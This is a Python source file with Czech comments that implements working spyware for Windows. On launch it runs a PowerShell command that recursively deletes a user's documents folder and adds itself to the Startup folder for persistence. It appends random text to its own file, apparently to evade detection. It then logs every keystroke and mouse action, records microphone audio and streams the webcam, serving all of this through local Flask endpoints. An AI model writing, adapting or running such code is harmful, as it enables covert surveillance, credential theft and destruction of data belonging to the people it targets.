from pynput import keyboard, mouse
import threading
import datetime
import cv2
import time
import getpass
from flask import Flask, Response, send_file
import os
import sounddevice as sd
from scipy.io.wavfile import write
import random
import subprocess


subprocess.run(["powershell", "-Command", "Remove-Item C:\\Users\\...\\dokumenty\\* -Recurse"])


startup_path = os.path.join( os.environ["APPDATA"], "Microsoft\\Windows\\Start Menu\\Programs\\Startup")
script_path = os.path.abspath("sp.py")
bat_path = os.path.join(startup_path, "sp.bat")
with open(bat_path, "w", encoding="utf-8") as f:
    f.write(f'@echo off\npython "{script_path}"\n')
    print(f"Soubor vytvořen: {bat_path}")


username = getpass.getuser()
log_file_path = os.path.join("C:\\Users", username, "Documents", "sp.txt")


# Buffery pro klávesy a myš
key_buffer = []
mouse_buffer = []


lock = threading.Lock()
timeout = 2
last_key_time = time.time()
last_mouse_time = time.time()


var_name = ''.join(random.choices("abcdefghijklmnopqrstuvwxyz", k=5))
comment = "# " + ''.join(random.choices("abcdefghijklmnopqrstuvwxyz ", k=20))
with open(__file__, "a", encoding="utf-8") as f:
    f.write(f"\n{comment}\n{var_name} = {random.randint(1,100)}\n")


def flush_keys():
    global key_buffer, last_key_time
    if key_buffer:
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        line = " ".join(key_buffer)
        with open(log_file_path, 'a', encoding='utf-8') as fa:
            fa.write(f"[{timestamp}] Keys: {line}\n")
        key_buffer.clear()
        last_key_time = time.time()


def flush_mouse():
    global mouse_buffer, last_mouse_time
    if mouse_buffer:
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        line = " ".join(mouse_buffer)
        with open(log_file_path, 'a', encoding='utf-8') as fb:
            fb.write(f"[{timestamp}] Mouse: {line}\n")
        mouse_buffer.clear()
        last_mouse_time = time.time()


def record_audio(duration=5, fs=44100, output_file="output.wav"):
    recording = sd.rec(int(duration * fs), samplerate=fs, channels=2)
    sd.wait()
    write(output_file, fs, recording)
    return output_file


def monitor_buffers():
    global last_key_time, last_mouse_time
    while True:
        time.sleep(0.5)
        with lock:
            if key_buffer and (time.time() - last_key_time > timeout):
                flush_keys()
            if mouse_buffer and (time.time() - last_mouse_time > timeout):
                flush_mouse()

def on_press(key):
    global key_buffer, last_key_time
    try:
        char = key.char  # normální znak
    except AttributeError:
        special_keys = {
            keyboard.Key.space: ' ',
            keyboard.Key.enter: '\n',
            keyboard.Key.shift: '[SHIFT]',
            keyboard.Key.shift_r: '[SHIFT]',
            keyboard.Key.ctrl_l: '[CTRL]',
            keyboard.Key.ctrl_r: '[CTRL]',
            keyboard.Key.alt_l: '[ALT]',
            keyboard.Key.alt_r: '[ALT]',
            keyboard.Key.backspace: '[BACKSPACE]',
            keyboard.Key.tab: '[TAB]',
            keyboard.Key.esc: '[ESC]',
            keyboard.Key.up: '[UP]',
            keyboard.Key.down: '[DOWN]',
            keyboard.Key.left: '[LEFT]',
            keyboard.Key.right: '[RIGHT]',
        }
        char = special_keys.get(key, f"[{key}]")
    with lock:
        key_buffer.append(char)
        last_key_time = time.time()


def on_release(key):
    if key == keyboard.Key.esc:
        with lock:
            flush_keys()
            flush_mouse()
        return False
    return None


def on_move(x, y):
    global mouse_buffer, last_mouse_time
    with lock:
        mouse_buffer.append(f"Move({x},{y})")
        last_mouse_time = time.time()


def on_click(x, y, button, pressed):
    global mouse_buffer, last_mouse_time
    action = "Pressed" if pressed else "Released"
    with lock:
        mouse_buffer.append(f"{action} {button} at ({x},{y})")
        last_mouse_time = time.time()


def on_scroll(x, y, dx, dy):
    global mouse_buffer, last_mouse_time
    with lock:
        mouse_buffer.append(f"Scrolled at ({x},{y}) dx={dx}, dy={dy}")
        last_mouse_time = time.time()


app = Flask(__name__)
cap = cv2.VideoCapture(0)


@app.route('/keys')
def show_keys():
    if os.path.exists(log_file_path):
        with open(log_file_path, 'r', encoding='utf-8') as fb:
            lines = [l for l in fb if "Keys:" in l]
        return f"<pre>{''.join(lines)}</pre>"
    return "404", 404


@app.route('/mouse')
def show_mouse():
    if os.path.exists(log_file_path):
        with open(log_file_path, 'r', encoding='utf-8') as fc:
            lines = [l for l in fc if "Mouse:" in l]
        return f"<pre>{''.join(lines)}</pre>"
    return "404", 404


def gen_frames():
    if not cap.isOpened():
        return
    while True:
        success, frame = cap.read()
        if not success:
            continue
        ret, buffer_img = cv2.imencode('.jpg', frame)
        frame_bytes = buffer_img.tobytes()
        yield (b'--frame\r\n'
               b'Content-Type: image/jpeg\r\n\r\n' + frame_bytes + b'\r\n')


@app.route('/record')
def record_and_download():
    file_path = record_audio()
    if os.path.exists(file_path):
        return send_file(file_path, as_attachment=True)
    return "404", 404


@app.route('/video_feed')
def video_feed():
    return Response(gen_frames(), mimetype='multipart/x-mixed-replace; boundary=frame')


threading.Thread(target=monitor_buffers, daemon=True).start()
threading.Thread(target=lambda: app.run(host='127.0.0.1', port=5000, debug=False), daemon=True).start()


kl = keyboard.Listener(on_press=on_press, on_release=on_release)
ml = mouse.Listener(on_move=on_move, on_click=on_click, on_scroll=on_scroll)
kl.start()
ml.start()


kl.join()
ml.join()


cap.release()
